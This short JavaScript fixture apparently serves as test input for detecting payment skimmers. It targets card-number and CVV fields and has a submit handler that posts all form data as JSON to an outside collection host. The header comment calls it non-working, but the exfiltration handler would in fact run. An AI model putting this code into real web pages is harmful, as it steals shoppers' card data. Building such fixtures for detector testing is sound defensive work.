// Fixture JS containing generic skimmer building blocks (NOT working malware).
var f = document.querySelectorAll("input[name='cc-number'], #card-code, .cvv");
document.addEventListener("submit", function(e){
  var data = new FormData(e.target);
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "https://abc123collect.top/upload");
  xhr.send(JSON.stringify(Object.fromEntries(data)));
});
var enc = new JSEncrypt(); enc.setPublicKey(" fixture-key ");
